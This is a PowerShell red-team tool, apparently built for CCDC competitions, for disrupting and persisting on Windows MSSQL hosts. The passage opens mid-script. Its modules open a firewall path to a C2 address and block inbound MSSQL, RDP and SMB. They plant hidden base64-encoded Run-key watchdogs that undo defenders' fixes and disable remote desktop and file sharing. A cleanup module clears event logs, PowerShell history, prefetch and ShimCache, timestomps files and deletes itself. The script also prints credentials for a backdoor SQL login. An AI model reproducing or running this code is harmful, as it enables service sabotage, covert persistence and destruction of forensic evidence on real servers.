    Remove-NetFirewallRule -DisplayName 'Allow-C2-Outbound' -ErrorAction SilentlyContinue
    try {
        New-NetFirewallRule `
            -DisplayName  'Allow-C2-Outbound' `
            -Direction    Outbound `
            -Protocol     TCP `
            -RemoteAddress $RedTeamIP `
            -Action       Allow `
            -Profile      Any `
            -Enabled      True `
            -ErrorAction  Stop | Out-Null
        Write-Success "Outbound allow rule created for C2 ($RedTeamIP)"
    } catch {
        Write-Err "C2 outbound allow rule failed: $_"
    }

    # -- Watchdog: re-plants block rules if blue team removes them ----------
    Write-Info "Installing PortFence watchdog Run key..."
    $watchPayload = @"
`$rules = @(
    @{Name='Block-MSSQL-Inbound'; Port=1433; Proto='TCP'},
    @{Name='Block-RDP-Inbound';   Port=3389; Proto='TCP'},
    @{Name='Block-SMB-Inbound';   Port=445;  Proto='TCP'}
)
foreach (`$r in `$rules) {
    `$existing = Get-NetFirewallRule -DisplayName `$r.Name -ErrorAction SilentlyContinue
    if (-not `$existing -or `$existing.Enabled -ne 'True') {
        Remove-NetFirewallRule -DisplayName `$r.Name -ErrorAction SilentlyContinue
        New-NetFirewallRule -DisplayName `$r.Name -Direction Inbound -Protocol `$r.Proto ``
            -LocalPort `$r.Port -Action Block -Profile Any -Enabled True -ErrorAction SilentlyContinue | Out-Null
    }
}
"@
    $watchEnc = [Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes($watchPayload))
    try {
        Set-ItemProperty -Path 'HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Run' `
            -Name 'NetDiagCacheHelper' `
            -Value "powershell.exe -NonInteractive -WindowStyle Hidden -EncodedCommand $watchEnc" `
            -Type String -Force
        Write-Success "PortFence watchdog Run key planted"
    } catch {
        Write-Err "Watchdog Run key failed: $_"
    }

    Write-Success "PortFence complete"
    Write-Warn "Ports 1433, 3389, 445 are now BLOCKED inbound -- scoring checks will fail"
    Write-Warn "Our reverse shell (outbound to $RedTeamIP`:$RedTeamPort) is unaffected"
}

# =============================================================================
# MODULE 5 -- SvcSmash  (T1489 / T1562.004)
# Belt-and-suspenders: disable RDP via registry + disable SMBv1 + watchdogs
# =============================================================================

function Invoke-SvcSmash {
    Write-Section "SvcSmash -- T1489 Service and Protocol Disruption"

    # -- RDP: disable via registry + change port ----------------------------
    Write-Section "Phase A -- RDP Disable"

    Write-Info "Disabling RDP via fDenyTSConnections..."
    try {
        Set-ItemProperty -Path 'HKLM:\SYSTEM\CurrentControlSet\Control\Terminal Server' `
            -Name 'fDenyTSConnections' -Value 1 -Type DWord -Force
        Write-Success "fDenyTSConnections=1 -- RDP connections refused"
    } catch {
        Write-Err "fDenyTSConnections change failed: $_"
    }

    # Change RDP port to a non-standard value (belt and suspenders if firewall is reversed)
    $rdpNewPort = 53389
    try {
        Set-ItemProperty -Path 'HKLM:\SYSTEM\CurrentControlSet\Control\Terminal Server\WinStations\RDP-Tcp' `
            -Name 'PortNumber' -Value $rdpNewPort -Type DWord -Force
        Write-Success "RDP listener port changed to $rdpNewPort"
    } catch {
        Write-Err "RDP port change failed: $_"
    }

    # Disable TermService
    try {
        Stop-Service -Name 'TermService' -Force -ErrorAction SilentlyContinue
        Set-Service  -Name 'TermService' -StartupType Disabled -ErrorAction SilentlyContinue
        Write-Success "TermService stopped and disabled"
    } catch {
        Write-Err "TermService disable failed: $_"
    }

    # -- SMB: disable SMBv1 and restrict shares -----------------------------
    Write-Section "Phase B -- SMB Hardening"

    # Disable SMBv1 (often what CCDC scoring checks for legacy compat)
    try {
        Set-SmbServerConfiguration -EnableSMB1Protocol $false -Force -ErrorAction Stop
        Write-Success "SMBv1 disabled"
    } catch {
        Write-Err "SMBv1 disable failed (may require restart): $_"
        # Registry fallback
        try {
            Set-ItemProperty -Path 'HKLM:\SYSTEM\CurrentControlSet\Services\LanmanServer\Parameters' `
                -Name 'SMB1' -Value 0 -Type DWord -Force
            Write-Success "SMBv1 disabled via registry (requires restart)"
        } catch {}
    }

    # Disable SMBv2/v3 (nuclear option -- breaks most SMB scoring)
    try {
        Set-SmbServerConfiguration -EnableSMB2Protocol $false -Force -ErrorAction Stop
        Write-Success "SMBv2/v3 disabled -- SMB scoring will fail"
    } catch {
        Write-Err "SMBv2 disable failed: $_"
    }

    # Stop and disable Server service (hosts SMB file sharing)
    # Note: this also breaks RPC-over-named-pipes and some WMI paths.
    # Only disable if PortFence is also active; this is belt-and-suspenders.
    try {
        Stop-Service -Name 'LanmanServer' -Force -ErrorAction SilentlyContinue
        Set-Service  -Name 'LanmanServer' -StartupType Disabled -ErrorAction SilentlyContinue
        Write-Success "LanmanServer (SMB) service stopped and disabled"
    } catch {
        Write-Err "LanmanServer disable failed: $_"
    }

    # -- Remove admin shares -------------------------------------------------
    Write-Info "Removing admin shares..."
    try {
        Set-ItemProperty -Path 'HKLM:\SYSTEM\CurrentControlSet\Services\LanmanServer\Parameters' `
            -Name 'AutoShareServer' -Value 0 -Type DWord -Force
        Set-ItemProperty -Path 'HKLM:\SYSTEM\CurrentControlSet\Services\LanmanServer\Parameters' `
            -Name 'AutoShareWks' -Value 0 -Type DWord -Force
        Write-Success "Admin shares (C$, ADMIN$) auto-create disabled"
    } catch {}

    @('C$', 'ADMIN$', 'IPC$') | ForEach-Object {
        try { Remove-SmbShare -Name $_ -Force -ErrorAction SilentlyContinue; Write-Info "Removed share: $_" } catch {}
    }

    # -- Watchdogs: re-apply disruption if blue team reverses ---------------
    Write-Info "Installing SvcSmash watchdog Run key..."
    $watchPayload = @"
Set-ItemProperty -Path 'HKLM:\SYSTEM\CurrentControlSet\Control\Terminal Server' ``
    -Name 'fDenyTSConnections' -Value 1 -Type DWord -Force -ErrorAction SilentlyContinue
`$svc = Get-Service 'TermService' -ErrorAction SilentlyContinue
if (`$svc -and `$svc.Status -eq 'Running') { Stop-Service 'TermService' -Force -ErrorAction SilentlyContinue }
`$svc2 = Get-Service 'LanmanServer' -ErrorAction SilentlyContinue
if (`$svc2 -and `$svc2.Status -eq 'Running') { Stop-Service 'LanmanServer' -Force -ErrorAction SilentlyContinue }
"@
    $watchEnc = [Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes($watchPayload))
    try {
        Set-ItemProperty -Path 'HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Run' `
            -Name 'SvcDiagController' `
            -Value "powershell.exe -NonInteractive -WindowStyle Hidden -EncodedCommand $watchEnc" `
            -Type String -Force
        Write-Success "SvcSmash watchdog Run key planted"
    } catch {
        Write-Err "Watchdog Run key failed: $_"
    }

    Write-Success "SvcSmash complete"
    Write-Info "RDP: disabled (port moved to $rdpNewPort, TermService stopped)"
    Write-Info "SMB: SMBv1+v2 disabled, LanmanServer stopped, admin shares removed"
}

# =============================================================================
# MODULE 6 -- MssqlShift  (T1070)
# Anti-forensics cleanup for all MSSQL disruption artifacts [ALWAYS LAST]
# This cleans indicators but does NOT restore services -- disruption stays.
# =============================================================================

function Invoke-MssqlShift {
    Write-Section "MssqlShift -- T1070 Anti-Forensics Cleanup [ALWAYS LAST]"
    Write-Warn "MssqlShift cleans indicators only -- service disruption remains in place"

    # -- Clear event logs ---------------------------------------------------
    Write-Section "Clearing Event Logs"
    @(
        'Security', 'System', 'Application',
        'Microsoft-Windows-PowerShell/Operational',
        'Windows PowerShell',
        'Microsoft-Windows-Sysmon/Operational',
        'Microsoft-Windows-TaskScheduler/Operational',
        'Microsoft-Windows-TerminalServices-LocalSessionManager/Operational',
        'Microsoft-Windows-SMBServer/Operational'
    ) | ForEach-Object {
        try {
            & "$env:SystemRoot\System32\wevtutil.exe" cl "$_" 2>$null
            Write-Success "Cleared: $_"
        } catch {}
    }

    # -- Clear SQL Server error log -----------------------------------------
    Write-Info "Cycling SQL Server error log..."
    if ($script:SqlConnStr) {
        _Invoke-SQL -ConnString $script:SqlConnStr -Query "EXEC sp_cycle_errorlog" -NonQuery | Out-Null
    }
    # Also delete old SQL log files
    $instanceKey  = _Get-SqlInstanceKey
    if ($instanceKey) {
        $sqlLogBase = "HKLM:\SOFTWARE\Microsoft\Microsoft SQL Server\$instanceKey\Setup"
        $sqlDir     = (Get-ItemProperty -Path $sqlLogBase -ErrorAction SilentlyContinue).SQLDataRoot
        if ($sqlDir) {
            $logDir = "$sqlDir\Log"
            if (Test-Path $logDir) {
                Get-ChildItem -Path $logDir -Filter 'ERRORLOG*' -ErrorAction SilentlyContinue |
                    Where-Object { $_.Name -ne 'ERRORLOG' } |
                    ForEach-Object {
                        try { Remove-Item $_.FullName -Force; Write-Success "Removed SQL log: $($_.Name)" } catch {}
                    }
            }
        }
    }

    # -- Clear PS ReadLine history ------------------------------------------
    Write-Section "Clearing PowerShell History"
    Get-ChildItem 'C:\Users' -Directory -ErrorAction SilentlyContinue | ForEach-Object {
        $hist = "$($_.FullName)\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt"
        if (Test-Path $hist) {
            try { Remove-Item $hist -Force; Write-Success "Cleared: $hist" } catch {}
        }
    }

    # -- Timestomp our watchdog Run key payloads are encoded so no files to stomp
    # -- but stomp the state file
    if (Test-Path $script:StateFile) {
        try {
            $refTime = (Get-Item "$env:SystemRoot\System32\ntdll.dll").LastWriteTime
            $f = Get-Item $script:StateFile -Force
            $f.LastWriteTime = $refTime; $f.CreationTime = $refTime; $f.LastAccessTime = $refTime
            Write-Success "State file timestomped"
        } catch {}
    }

    # -- Delete prefetch files for tools we used ----------------------------
    $prefetchDir = "$env:SystemRoot\Prefetch"
    @('POWERSHELL.EXE-*.pf', 'SQLCMD.EXE-*.pf', 'NTDSUTIL.EXE-*.pf', 'SC.EXE-*.pf') | ForEach-Object {
        Get-Item -Path "$prefetchDir\$_" -ErrorAction SilentlyContinue | ForEach-Object {
            try { Remove-Item $_.FullName -Force; Write-Success "Removed prefetch: $($_.Name)" } catch {}
        }
    }

    # -- Remove SQL Agent job footprint (job stays but remove obvious name) -
    # We intentionally leave the agent job running since it provides persistence.
    # Only run this if you want to fully clean up at end of engagement.
    Write-Warn "Leaving SQL Agent job in place for continued persistence"
    Write-Warn "To remove: sqlcmd -S <host>,$SqlNewPort -U <backdoor> -P <pass> -Q `"EXEC msdb.dbo.sp_delete_job @job_name=N'Database Health Statistics'`""

    # -- Remove watchdog Run keys -------------------------------------------
    Write-Section "Removing Watchdog Run Keys"
    @('SqlDiagnosticHelper', 'NetDiagCacheHelper', 'SvcDiagController') | ForEach-Object {
        try {
            Remove-ItemProperty -Path 'HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Run' `
                -Name $_ -Force -ErrorAction Stop
            Write-Success "Removed Run key: $_"
        } catch {}
    }
    Write-Warn "Run keys removed -- watchdogs inactive; re-run SvcSmash/PortFence if blue team reverts"

    # -- Wipe state file ----------------------------------------------------
    if (Test-Path $script:StateFile) {
        try { Remove-Item $script:StateFile -Force; Write-Success "State file removed" } catch {}
    }

    # -- ShimCache wipe -----------------------------------------------------
    try {
        Remove-ItemProperty -Path 'HKLM:\SYSTEM\CurrentControlSet\Control\Session Manager\AppCompatCache' `
            -Name 'AppCompatCache' -Force -ErrorAction Stop
        Write-Success "ShimCache (AppCompatCache) cleared"
    } catch {}

    # -- Self-delete via deferred VBScript ----------------------------------
    Write-Section "Scheduling Self-Deletion"
    $scriptPath = $MyInvocation.ScriptName
    if ($scriptPath -and (Test-Path $scriptPath)) {
        $vbs = @"
WScript.Sleep 2000
Set fso = CreateObject("Scripting.FileSystemObject")
On Error Resume Next
fso.DeleteFile "$scriptPath", True
"@
        $vbsPath = "$env:TEMP\ms$([System.IO.Path]::GetRandomFileName().Replace('.',''))"
        try {
            $vbs | Set-Content -LiteralPath $vbsPath -Encoding ASCII -Force
            Start-Process 'wscript.exe' -ArgumentList "/nologo `"$vbsPath`"" -WindowStyle Hidden
            Write-Success "Self-deletion scheduled"
        } catch {}
    }

    Write-Success "MssqlShift complete -- forensic indicators cleaned"
}

# =============================================================================
# MODULE METADATA
# =============================================================================

$_ModuleOrder = @(
    'SqlPoison',
    'SqlConfig',
    'SqlAgent',
    'PortFence',
    'SvcSmash',
    'MssqlShift'
)

$_ModuleMitre = @{
    'SqlPoison'  = 'T1098.001/T1505.001'
    'SqlConfig'  = 'T1562'
    'SqlAgent'   = 'T1053.002'
    'PortFence'  = 'T1562.004'
    'SvcSmash'   = 'T1489/T1562.004'
    'MssqlShift' = 'T1070'
}

$_ModuleRole = @{
    'SqlPoison'  = 'MSSQL'
    'SqlConfig'  = 'MSSQL'
    'SqlAgent'   = 'MSSQL'
    'PortFence'  = 'All'
    'SvcSmash'   = 'All'
    'MssqlShift' = 'All (LAST)'
}

$_nameAliases = @{
    '1' = 'SqlPoison';  'sqlpoison'  = 'SqlPoison';  'poison'  = 'SqlPoison';  'sql'    = 'SqlPoison'
    '2' = 'SqlConfig';  'sqlconfig'  = 'SqlConfig';  'config'  = 'SqlConfig';  'port'   = 'SqlConfig'
    '3' = 'SqlAgent';   'sqlagent'   = 'SqlAgent';   'agent'   = 'SqlAgent';   'job'    = 'SqlAgent'
    '4' = 'PortFence';  'portfence'  = 'PortFence';  'fence'   = 'PortFence';  'fw'     = 'PortFence'
    '5' = 'SvcSmash';   'svcsmash'   = 'SvcSmash';   'smash'   = 'SvcSmash';   'rdp'    = 'SvcSmash'
    '6' = 'MssqlShift'; 'mssqlshift' = 'MssqlShift'; 'shift'   = 'MssqlShift'; 'clean'  = 'MssqlShift'
}

# =============================================================================
# DISPLAY / MENU FUNCTIONS
# =============================================================================

function Resolve-ModuleName {
    param([string]$Token)
    $key = $Token.ToLower().Trim()
    if ($_nameAliases.ContainsKey($key)) { return $_nameAliases[$key] }
    $match = $_ModuleOrder | Where-Object { $_.ToLower() -eq $key }
    if ($match) { return $match }
    Write-Warn "Unrecognized module token: '$Token'"
    return $null
}

function Show-Status {
    $state = Read-StateFile
    Write-Host ""
    Write-Host "=================== MSSQL Disrupt Module State ===================" -ForegroundColor Cyan
    Write-Host ("  {0,-16} {1,-10} {2,-21} {3}" -f "Module", "Status", "Timestamp", "Notes") -ForegroundColor DarkCyan
    Write-Host "-------------------------------------------------------------------" -ForegroundColor DarkCyan
    foreach ($modName in $_ModuleOrder) {
        $row       = $state[$modName]
        $status    = if ($row) { $row.Status    } else { '-' }
        $timestamp = if ($row) { $row.Timestamp } else { '-' }
        $notes     = if ($row) { $row.Notes     } else { '' }
        $color = switch ($status) {
            'SUCCESS' { 'Green'  }
            'FAILED'  { 'Red'    }
            'RUNNING' { 'Yellow' }
            default   { 'Gray'   }
        }
        Write-Host ("  {0,-16} {1,-10} {2,-21} {3}" -f $modName, $status, $timestamp, $notes) `
            -ForegroundColor $color
    }
    Write-Host "===================================================================" -ForegroundColor Cyan
    Write-Host ""
    if ($state['SqlPoison'] -and $state['SqlPoison'].Notes) {
        Write-Warn "BACKDOOR CREDS (from state): $($state['SqlPoison'].Notes)"
    }
    Write-Host ""
}

function Show-Menu {
    $state = Read-StateFile
    Write-Host ""
    Write-Host "╔══════════════════════════════════════════════════════════════════════╗" -ForegroundColor Red
    Write-Host ("║  CCDC MSSQL DISRUPT  |  MSSQL:{0,-5}  Agent:{1,-5}  Port->:{2}        ║" -f `
        $(if ($script:IsMSSQL) { 'YES  ' } else { 'NO   ' }),
        $(if ($script:IsSQLAgent) { 'YES' } else { 'NO ' }),
        $SqlNewPort) -ForegroundColor Red
    Write-Host "╠═══╦══════════════════╦══════════════════════╦═════════╦════════════╣" -ForegroundColor Red
    Write-Host "║ # ║ Module           ║ MITRE                ║ Role    ║ Status     ║" -ForegroundColor Red
    Write-Host "╠═══╬══════════════════╬══════════════════════╬═════════╬════════════╣" -ForegroundColor Red

    $i = 1
    foreach ($modName in $_ModuleOrder) {
        $row        = $state[$modName]
        $status     = if ($row) { $row.Status } else { '-' }
        $roleLabel  = $_ModuleRole[$modName]
        $mitre      = $_ModuleMitre[$modName]
        $statusLabel = switch ($status) {
            'SUCCESS' { 'SUCCESS  ' }
            'FAILED'  { 'FAILED   ' }
            'RUNNING' { 'RUNNING  ' }
            default   { '-        ' }
        }
        $lineColor = switch ($status) {
            'SUCCESS' { 'Green'  }
            'FAILED'  { 'Red'    }
            'RUNNING' { 'Yellow' }
            default   { 'White'  }
        }
        Write-Host ("║ {0} ║ {1,-16} ║ {2,-20} ║ {3,-7} ║ {4,-10} ║" -f `
            $i, $modName, $mitre, $roleLabel, $statusLabel.Trim()) -ForegroundColor $lineColor
        $i++
    }

    Write-Host "╠═══╩══════════════════╩══════════════════════╩═════════╩════════════╣" -ForegroundColor Red
    Write-Host "║  ORDER: SqlPoison -> SqlConfig -> SqlAgent -> PortFence -> SvcSmash  ║" -ForegroundColor DarkRed
    Write-Host "║  Enter: number(s)  name(s)  A=All  Q=Quit  MssqlShift ALWAYS last   ║" -ForegroundColor DarkRed
    Write-Host "╚══════════════════════════════════════════════════════════════════════╝" -ForegroundColor Red
    Write-Host ""
}

# =============================================================================
# RUN-MODULES -- ordered dispatch with state tracking
# =============================================================================

function Run-Modules {
    param([string[]]$Selection)

    $toRun = $_ModuleOrder | Where-Object { $_ -in $Selection }

    if ($toRun.Count -eq 0) {
        Write-Warn "No modules to run"
        return
    }

    $sessionResults = @{}

    foreach ($modName in $toRun) {

        $currentState = (Read-StateFile)[$modName]
        if ($Resume -and $currentState -and $currentState.Status -eq 'SUCCESS') {
            Write-Info "RESUME: Skipping $modName (already SUCCESS at $($currentState.Timestamp))"
            $sessionResults[$modName] = 'SKIPPED(resume)'
            continue
        }

        Set-ModuleState -Module $modName -Status 'RUNNING'

        Write-Host ""
        Write-Host "╔══════════════════════════════════════════════════════════════════════╗" -ForegroundColor Cyan
        Write-Host ("║  Running: {0,-59} ║" -f $modName) -ForegroundColor Cyan
        Write-Host "╚══════════════════════════════════════════════════════════════════════╝" -ForegroundColor Cyan

        $sw     = [System.Diagnostics.Stopwatch]::StartNew()
        $status = 'SUCCESS'

        try {
            switch ($modName) {
                'SqlPoison'  { Invoke-SqlPoison  }
                'SqlConfig'  { Invoke-SqlConfig  }
                'SqlAgent'   { Invoke-SqlAgent   }
                'PortFence'  { Invoke-PortFence  }
                'SvcSmash'   { Invoke-SvcSmash   }
                'MssqlShift' { Invoke-MssqlShift }
            }
        } catch {
            Write-Err "Module $modName threw unhandled exception: $_"
            $status = 'FAILED'
        }

        $sw.Stop()
        $elapsed = "$([int]$sw.Elapsed.TotalSeconds)s"

        if ($status -eq 'SUCCESS') {
            Write-Success "$modName complete ($elapsed)"
        } else {
            Write-Err "$modName FAILED ($elapsed)"
        }

        Set-ModuleState -Module $modName -Status $status -Notes $elapsed
        $sessionResults[$modName] = $status
    }

    Write-Host ""
    Write-Host "========================= Session Summary =========================" -ForegroundColor Cyan
    foreach ($m in $toRun) {
        $r = $sessionResults[$m]
        $color = switch -Wildcard ($r) {
            'SUCCESS'  { 'Green'    }
            'FAILED'   { 'Red'      }
            'SKIPPED*' { 'DarkGray' }
            default    { 'Yellow'   }
        }
        Write-Host ("  {0,-20}  {1}" -f $m, $r) -ForegroundColor $color
    }

    # Print backdoor creds if SqlPoison ran this session
    if ($sessionResults['SqlPoison'] -eq 'SUCCESS' -and $script:SqlBackdoorLogin) {
        Write-Host ""
        Write-Host "  BACKDOOR SQL LOGIN:" -ForegroundColor Yellow
        Write-Host "    Login:    $($script:SqlBackdoorLogin)" -ForegroundColor Yellow
        Write-Host "    Password: $($script:SqlBackdoorPassword)" -ForegroundColor Yellow
        Write-Host "    Port:     $SqlNewPort (after SqlConfig)" -ForegroundColor Yellow
        Write-Host "    Connect:  sqlcmd -S $env:COMPUTERNAME,$SqlNewPort -U $($script:SqlBackdoorLogin) -P `"$($script:SqlBackdoorPassword)`"" -ForegroundColor Yellow
    }

    Write-Host "===================================================================" -ForegroundColor Cyan
    Write-Host ""
}

# =============================================================================
# ROLE DETECTION
# =============================================================================

$script:IsMSSQL    = $null -ne (Get-Service -Name 'MSSQLSERVER' -ErrorAction SilentlyContinue)
$script:IsSQLAgent = ($null -ne (Get-Service -Name 'SQLSERVERAGENT' -ErrorAction SilentlyContinue)) -and
                     ((Get-Service -Name 'SQLSERVERAGENT' -ErrorAction SilentlyContinue).Status -eq 'Running')

# =============================================================================
# BANNER
# =============================================================================

function Show-Banner {
    Write-Host ""
    Write-Host " ///////////////////////////////\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\" -ForegroundColor Red
    Write-Host "   CCDC WINDOWS -- MSSQL BOX DISRUPTION + PERSISTENCE" -ForegroundColor Red
    Write-Host "   SqlPoison . SqlConfig . SqlAgent . PortFence" -ForegroundColor DarkRed
    Write-Host "   SvcSmash . MssqlShift" -ForegroundColor DarkRed
    Write-Host "   Targets: MSSQL-MSSQL  MSSQL-RDP  MSSQL-SMB scoring checks" -ForegroundColor DarkYellow
    Write-Host " \\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\\///////////////////////////////  " -ForegroundColor Red
    Write-Host ""
}

# =============================================================================
# MAIN
# =============================================================================

Show-Banner
Write-Info "Detected: MSSQL=$($script:IsMSSQL)  SQLAgent=$($script:IsSQLAgent)"
Write-Info "SQL new port: $SqlNewPort  |  C2: $RedTeamIP`:$RedTeamPort"
Write-Host ""

if ($Status) {
    Show-Status
    exit 0
}

if ($All) {
    Run-Modules $_ModuleOrder
    exit 0
}

if ($Modules.Count -gt 0) {
    $resolved = @($Modules | ForEach-Object { Resolve-ModuleName $_ } | Where-Object { $_ })
    if ($resolved.Count -eq 0) {
        Write-Err "No valid module names or numbers in -Modules parameter."
        exit 1
    }
    Run-Modules $resolved
    exit 0
}

# Interactive menu loop
while ($true) {
    Show-Menu
    $choice = Read-Host "Choice"

    if ($choice -match '^[Qq]') {
        Write-Info "Session ended."
        Show-Status
        break
    }

    if ($choice -match '^[Aa]') {
        Run-Modules $_ModuleOrder
        continue
    }

    $tokens    = $choice -split '[,\s]+' | Where-Object { $_.Trim() }
    $selection = @($tokens | ForEach-Object { Resolve-ModuleName $_ } | Where-Object { $_ })

    if ($selection.Count -gt 0) {
        Run-Modules $selection
    } else {
        Write-Warn "No valid module names or numbers recognized. Type A or module number(s)."
    }
}
